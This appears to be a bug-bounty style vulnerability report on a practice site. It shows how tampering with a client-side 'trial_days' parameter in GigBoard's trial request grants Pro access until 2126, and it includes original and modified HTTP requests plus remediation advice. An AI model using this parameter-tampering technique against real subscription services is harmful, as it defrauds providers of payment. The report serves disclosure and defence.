## Title
GigBoard - Subscription Trial Duration Manipulation Allows 100-Year Free Pro Access

## Description
**Affected URL:** https://gigboard.pwnedbox.site/upgrade/trial (initiated from https://gigboard.pwnedbox.site/upgrade)

A business logic vulnerability exists in the free trial activation endpoint (`/upgrade/trial`) on `gigboard.pwnedbox.site`. While the Pro subscription trial is advertised as a 7-day free trial (`₹999/mo` thereafter), the application passes the trial duration directly in the client-controlled `trial_days=7` POST parameter. Because the server fails to enforce a maximum trial duration or hardcode the 7-day trial period on the backend, an attacker can intercept the request and inflate `trial_days` to a massive integer value, extending their Pro trial expiration date by 100 years (`07 Nov 2126`) without paying.

## Steps to Reproduce
1. Log in to `https://gigboard.pwnedbox.site/` with a free account (`test@test.com`) and navigate to the **Upgrade** page (`https://gigboard.pwnedbox.site/upgrade`).
2. Click **Start 7-Day Free Trial** under the **Pro** tier and intercept the `POST /upgrade/trial` request in a proxy tool (e.g., Burp Suite).
3. Modify the `trial_days` parameter in the request body from `7` to a large integer (e.g., `7000000000000000000000000000000000000`) and forward the request.
4. Navigate to the **Dashboard** (`https://gigboard.pwnedbox.site/dashboard`) and observe under **Plan & Billing** that the account is upgraded to `Pro (trial)` with the **Trial ends** date set to `07 Nov 2126`.

## POC (Proof of Concept)
**Target Endpoint:** `https://gigboard.pwnedbox.site/upgrade/trial`

**Original HTTP Request:**
```http
POST /upgrade/trial HTTP/2
Host: gigboard.pwnedbox.site
Cookie: GIGBOARDSID=d7edc09b1223a29d3502704788ec2f88
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

_csrf=80d87436902860bb2fc69224b7b6b30d&plan=pro&trial_days=7
```

**Manipulated HTTP Request:**
```http
POST /upgrade/trial HTTP/2
Host: gigboard.pwnedbox.site
Cookie: GIGBOARDSID=d7edc09b1223a29d3502704788ec2f88
Content-Type: application/x-www-form-urlencoded
Content-Length: 96

_csrf=80d87436902860bb2fc69224b7b6b30d&plan=pro&trial_days=7000000000000000000000000000000000000
```

**Visual Evidence:**
- Upgrade page (`gigboard.pwnedbox.site/upgrade`) advertising the `₹999/mo` Pro plan with a **7-Day Free Trial**.
  <img width="1423" height="742" alt="Screenshot 2026-12-01 214213" src="https://github.com/user-attachments/assets/91ab52b6-a803-4452-b9fc-462b7fc9203d" /><br><br>

- Burp Suite intercept of `POST /upgrade/trial` modifying `trial_days=7` to `trial_days=7000000000000000000000000000000000000`.
  <img width="847" height="700" alt="Screenshot 2026-12-01 214231" src="https://github.com/user-attachments/assets/ccd18b91-2883-4302-9d64-da47254c8ddb" /><br><br>

- Authenticated GigBoard dashboard (`gigboard.pwnedbox.site/dashboard`) confirming `Pro (trial)` status with **Trial ends** set to `07 Nov 2126`.
  <img width="1457" height="635" alt="Screenshot 2026-12-01 214253" src="https://github.com/user-attachments/assets/b3d08989-cd9f-4d4c-917e-a48961c21aac" /><br>


## Impact
Because subscription trial duration is accepted from a client-controlled parameter:
- **Subscription & Revenue Bypass:** Attackers gain perpetual access to paid Pro features (`Unlimited gigs`, `Featured listing placement`, `Pro badge`, `Full analytics dashboard`, `Priority support`, and `Earnings insights`) for 100 years (`07 Nov 2126`) without paying the `₹999/mo` subscription fee.
- **Integer Overflow / Date Calculation Risk:** Passing arbitrarily large numeric strings into date calculation routines can cause integer overflow or unexpected expiration timestamps.

## Remediation
1. **Remove `trial_days` from Client Requests:** Accept only the selected `plan` identifier (`plan=pro`) from the client and determine the trial duration (`7` days) exclusively from server-side plan configuration.
2. **Enforce Strict Server-Side Bounds:** Validate all numeric inputs against strict upper and lower limits (e.g., `1 <= trial_days <= 7`) and reject out-of-range or non-integer values with `400 Bad Request`.
